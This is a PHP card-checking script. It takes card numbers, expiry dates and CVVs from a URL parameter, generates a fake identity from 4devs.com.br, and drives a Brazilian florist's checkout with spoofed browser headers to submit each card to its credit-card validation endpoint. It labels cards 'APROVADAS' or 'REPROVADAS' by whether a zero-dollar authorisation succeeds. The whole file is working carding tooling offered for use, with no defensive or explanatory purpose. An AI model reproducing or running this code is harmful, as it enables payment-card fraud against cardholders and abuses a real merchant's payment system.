<?php
session_start();
$time = time();

function getStr($string, $start, $end) {
    $str = explode($start, $string);
    if (isset($str[1])) {
        $str = explode($end, $str[1]);
        return $str[0];
    }
    return false;
}

function get_str_nth(string $string, string $start, string $end, int $n) {
    $parts = explode($start, $string);
    if (count($parts) <= $n) {
        return false;
    }
    $slice = $parts[$n];
    $endPos = strpos($slice, $end);
    if ($endPos === false) {
        return false;
    }
    return substr($slice, 0, $endPos);
}

function multiexplode($string) {
    $delimiters = array("|", ";", ":", "/", "»", "«", ">", "<", " ");
    $one = str_replace($delimiters, $delimiters[0], $string);
    $two = explode($delimiters[0], $one);
    return $two;
}

function curl_init_with_options(string $url, string $method = 'GET', $postFields = null, array $headers = []) {
    global $cookieFile, $useragent;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_ENCODING, '');
    curl_setopt($ch, CURLOPT_MAXREDIRS, 10);
    curl_setopt($ch, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_1_1);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_HEADER, false);

    if (!isset($cookieFile) || $cookieFile === '') {
        $cookieFile = __DIR__ . '/cookies.txt';
    }
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookieFile);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookieFile);

    if (!isset($useragent) || $useragent === '') {
        $useragent = "Mozilla/5.0 (Windows NT " . rand(6, 10) . ".0; Win64; x64) AppleWebKit/" . rand(500, 600) . ".0 (KHTML, like Gecko) Chrome/" . rand(100, 120) . ".0." . rand(4000, 5000) . "." . rand(100, 300) . " Safari/" . rand(500, 600) . ".0";
    }
    curl_setopt($ch, CURLOPT_USERAGENT, $useragent);

    if (!empty($headers)) {
        curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    }

    if (strtoupper($method) === 'POST') {
        curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
        if ($postFields !== null) {
            curl_setopt($ch, CURLOPT_POSTFIELDS, $postFields);
        }
    } else {
        curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
    }

    return $ch;
}

$email = 'colombiasuporte' . rand(100, 100000) . '@gmail.com';
$useragent = "Mozilla/5.0 (Windows NT " . rand(6, 10) . ".0; Win64; x64) AppleWebKit/" . rand(500, 600) . ".0 (KHTML, like Gecko) Chrome/" . rand(100, 120) . ".0." . rand(4000, 5000) . "." . rand(100, 300) . " Safari/" . rand(500, 600) . ".0";
$cookieFile = __DIR__ . '/cookies.txt';

extract($_GET);

if (!isset($lista) || trim($lista) === '') {
    $lista = '';
}

$lista = str_replace(" ", "|", $lista);
$lista = str_replace("%20", "|", $lista);
$lista = preg_replace('/[ -]+/', '-', $lista);
$lista = str_replace("/", "|", $lista);
$separar = explode("|", $lista);

$cc  = isset($separar[0]) ? $separar[0] : '';
$mes = isset($separar[1]) ? $separar[1] : '';
$ano = isset($separar[2]) ? $separar[2] : '';
$cvv = isset($separar[3]) ? $separar[3] : '';
$lista = ("$cc|$mes|$ano|$cvv");

$mes1 = intval($mes);
if ($ano !== '') {
    $ano = substr($ano, -2);
}

$postUrl = 'https://www.4devs.com.br/ferramentas_online.php';
$postData = 'acao=gerar_pessoa&sexo=I&pontuacao=S&idade=0&cep_estado=&txt_qtde=1&cep_cidade=';

$headers = [
    'User-Agent: ' . $useragent,
    'Content-Type: application/x-www-form-urlencoded',
    'sec-ch-ua-platform: "Windows"',
    'sec-ch-ua: "Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'origin: https://www.4devs.com.br',
    'sec-fetch-site: same-origin',
    'sec-fetch-mode: cors',
    'sec-fetch-dest: empty',
    'referer: https://www.4devs.com.br/gerador_de_pessoas',
    'accept-language: pt',
    'priority: u=1, i',
];

$curl = curl_init_with_options($postUrl, 'POST', $postData, $headers);
$response = curl_exec($curl);

if ($response === false) {
    $err = curl_error($curl);
    curl_close($curl);
    echo "curl_error: " . htmlspecialchars($err);
    exit;
}
curl_close($curl);

$nome = getStr($response, '"nome":"', '"');
$cpf  = getStr($response, '"cpf":"', '"');







$curl = curl_init();

curl_setopt_array($curl, [
  CURLOPT_URL => 'https://www.cameliaflores.com.br/checkoutopt/ajax/addCustom/',
  CURLOPT_RETURNTRANSFER => true,
  CURLOPT_ENCODING => '',
              CURLOPT_COOKIEFILE => getcwd() . '/cookies.txt',
CURLOPT_COOKIEJAR  => getcwd() . '/cookies.txt',
  CURLOPT_MAXREDIRS => 10,
  CURLOPT_TIMEOUT => 30,
  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
  CURLOPT_CUSTOMREQUEST => 'POST',
  CURLOPT_POSTFIELDS => 'product_id=16',
  CURLOPT_HTTPHEADER => [
    'accept: */*',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'connection: keep-alive',
    'content-type: application/x-www-form-urlencoded; charset=UTF-8',
    'host: www.cameliaflores.com.br',
    'origin: https://www.cameliaflores.com.br',
    'referer: https://www.cameliaflores.com.br/duplo-colombiano.html',
    'sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'sec-ch-ua-platform: "Windows"',
    'sec-fetch-dest: empty',
    'sec-fetch-mode: cors',
    'sec-fetch-site: same-origin',
    'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
    'x-requested-with: XMLHttpRequest'
  ],
]);

$response = curl_exec($curl);

curl_close($curl);




$curl = curl_init();

curl_setopt_array($curl, [
  CURLOPT_URL => 'https://www.cameliaflores.com.br/checkout/cart/',
  CURLOPT_RETURNTRANSFER => true,
  CURLOPT_ENCODING => '',
            CURLOPT_COOKIEFILE => getcwd() . '/cookies.txt',
CURLOPT_COOKIEJAR  => getcwd() . '/cookies.txt',
  CURLOPT_MAXREDIRS => 10,
  CURLOPT_TIMEOUT => 30,
  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
  CURLOPT_CUSTOMREQUEST => 'GET',
  CURLOPT_HTTPHEADER => [
    'accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'connection: keep-alive',
    'host: www.cameliaflores.com.br',
    'referer: https://www.cameliaflores.com.br/caixa-de-rosas-chocolate.html',
    'sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'sec-ch-ua-platform: "Windows"',
    'sec-fetch-dest: document',
    'sec-fetch-mode: navigate',
    'sec-fetch-site: same-origin',
    'sec-fetch-user: ?1',
    'upgrade-insecure-requests: 1',
    'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'
  ],
]);

$response = curl_exec($curl);

curl_close($curl);



$curl = curl_init();

curl_setopt_array($curl, [
  CURLOPT_URL => 'https://www.cameliaflores.com.br/sgpico/ajax/verificarStatusCompra',
  CURLOPT_RETURNTRANSFER => true,
  CURLOPT_ENCODING => '',
              CURLOPT_COOKIEFILE => getcwd() . '/cookies.txt',
CURLOPT_COOKIEJAR  => getcwd() . '/cookies.txt',
  CURLOPT_MAXREDIRS => 10,
  CURLOPT_TIMEOUT => 30,
  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
  CURLOPT_CUSTOMREQUEST => 'POST',
  CURLOPT_HTTPHEADER => [
    'accept: application/json, text/javascript, */*; q=0.01',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'connection: keep-alive',
    'host: www.cameliaflores.com.br',
    'origin: https://www.cameliaflores.com.br',
    'referer: https://www.cameliaflores.com.br/checkout/cart/',
    'sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'sec-ch-ua-platform: "Windows"',
    'sec-fetch-dest: empty',
    'sec-fetch-mode: cors',
    'sec-fetch-site: same-origin',
    'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
    'x-requested-with: XMLHttpRequest'
  ],
]);

$response = curl_exec($curl);

curl_close($curl);




$curl = curl_init();

curl_setopt_array($curl, [
  CURLOPT_URL => 'https://www.cameliaflores.com.br/checkoutopt/index/pagamento/',
  CURLOPT_RETURNTRANSFER => true,
  CURLOPT_ENCODING => '',
              CURLOPT_COOKIEFILE => getcwd() . '/cookies.txt',
CURLOPT_COOKIEJAR  => getcwd() . '/cookies.txt',
  CURLOPT_MAXREDIRS => 10,
  CURLOPT_TIMEOUT => 30,
  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
  CURLOPT_CUSTOMREQUEST => 'GET',
  CURLOPT_HTTPHEADER => [
    'accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'connection: keep-alive',
    'host: www.cameliaflores.com.br',
    'referer: https://www.cameliaflores.com.br/checkout/cart/',
    'sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'sec-ch-ua-platform: "Windows"',
    'sec-fetch-dest: document',
    'sec-fetch-mode: navigate',
    'sec-fetch-site: same-origin',
    'sec-fetch-user: ?1',
    'upgrade-insecure-requests: 1',
    'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'
  ],
]);

$response = curl_exec($curl);

curl_close($curl);



$curl = curl_init();

curl_setopt_array($curl, [
  CURLOPT_URL => 'https://www.cameliaflores.com.br/checkoutopt/ajax/validarCartaoCredito/',
  CURLOPT_RETURNTRANSFER => true,
  CURLOPT_ENCODING => '',
              CURLOPT_COOKIEFILE => getcwd() . '/cookies.txt',
CURLOPT_COOKIEJAR  => getcwd() . '/cookies.txt',
  CURLOPT_MAXREDIRS => 10,
  CURLOPT_TIMEOUT => 30,
  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
  CURLOPT_CUSTOMREQUEST => 'POST',
  CURLOPT_POSTFIELDS => 'titular_1=ivan+pereirea&numero_cartao_1='.$cc.'&validade_1='.$mes.'%2F'.$ano.'&cvv_1='.$cvv.'',
  CURLOPT_HTTPHEADER => [
    'accept: application/json, text/javascript, */*; q=0.01',
    'accept-language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
    'connection: keep-alive',
    'content-type: application/x-www-form-urlencoded; charset=UTF-8',
    'host: www.cameliaflores.com.br',
    'origin: https://www.cameliaflores.com.br',
    'referer: https://www.cameliaflores.com.br/checkoutopt/index/pagamento/',
    'sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    'sec-ch-ua-mobile: ?0',
    'sec-ch-ua-platform: "Windows"',
    'sec-fetch-dest: empty',
    'sec-fetch-mode: cors',
    'sec-fetch-site: same-origin',
    'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
    'x-requested-with: XMLHttpRequest'
  ],
]);

$response = curl_exec($curl);

curl_close($curl);

if (strpos($response, "Zero dollar transaction success") !== false) {
    echo "APROVADAS ⇴ $cc|$mes|20$ano|$cvv ⇴ {> ADICIONADO ✅ <} Retorno: Zero dollar transaction success ⇴ (DEBITOU)";
} elseif (strpos($response, "Zero dollar transaction denied") !== false) {
    echo "REPROVADAS ⇴ $cc|$mes|20$ano|$cvv ⇴ {> DENIED ❌ <} Retorno: Zero dollar transaction denied";
} else {
    echo "⚠️  RETORNO DESCONHECIDO: $response";
}
